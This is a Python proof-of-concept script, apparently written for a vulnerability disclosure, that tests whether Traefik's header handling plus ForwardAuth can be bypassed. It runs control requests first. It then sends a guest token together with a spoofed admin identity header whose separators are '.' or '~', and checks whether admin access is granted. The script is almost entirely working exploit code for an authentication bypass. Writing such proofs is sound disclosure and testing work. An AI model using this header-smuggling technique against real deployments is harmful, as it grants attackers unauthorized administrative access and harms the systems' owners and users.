#!/usr/bin/env python3
"""Proof: Traefik v3.7.6 underscoreHeadersStrategy=delete + ForwardAuth can be bypassed with a
header name using '.' (or '~') instead of '-'/'_'. usage: python3 -I proof.py http://127.0.0.1:8080"""
import socket, sys, json
from urllib.parse import urlsplit

u = urlsplit(sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:8080')
HOST, PORT = u.hostname, u.port or 80
GUEST = 'Authorization: Bearer guest-token-0001\r\n'

def get(path, extra=''):
    raw = (f'GET {path} HTTP/1.1\r\nHost: {HOST}:{PORT}\r\n{extra}Connection: close\r\n\r\n').encode('latin1')
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.sendall(raw)
    data = b''
    while True:
        c = s.recv(65536)
        if not c: break
        data += c
    s.close()
    head, _, body = data.decode('latin1').partition('\r\n\r\n')
    code = int(head.split(' ', 2)[1])
    try: body = json.loads(body)
    except Exception: pass
    return code, body

def fail(msg):
    print('FAIL:', msg); sys.exit(1)

# Users are fixed in the sign-in service (guest-token-0001 -> "guest"); no data to create.
# Controls: the permission rule holds for normal and underscore-spoofed requests.
c, b = get('/admin')
print('control 1 (no token)                 ->', c, b)
if c != 401: fail('unauthenticated request was not refused')
c, b = get('/admin', GUEST)
print('control 2 (guest)                    ->', c, b)
if c != 403: fail('guest was not denied /admin')
c, b = get('/admin', GUEST + 'X-Authenticated-User: admin\r\n')
print('control 3 (guest, dash spoof)        ->', c, b)
if c != 403: fail('dash-form spoof not overwritten by ForwardAuth')
c, b = get('/admin', GUEST + 'X_Authenticated_User: admin\r\n')
print('control 4 (guest, underscore spoof)  ->', c, b)
if c != 403: fail('underscore-form spoof not removed (delete strategy not active?)')

# Gap: same spoof with '.' as separator survives both ForwardAuth and the delete strategy.
ok = False
for name in ('X.Authenticated.User', 'X~Authenticated~User'):
    c, b = get('/admin', GUEST + f'{name}: admin\r\n')
    print(f'gap (guest, {name}) ->', c, b)
    if c == 200 and isinstance(b, dict) and b.get('user') == 'admin' and b.get('area') == 'admin':
        ok = True
if not ok: fail('gap not shown')
print('PROOF: OK')
sys.exit(0)
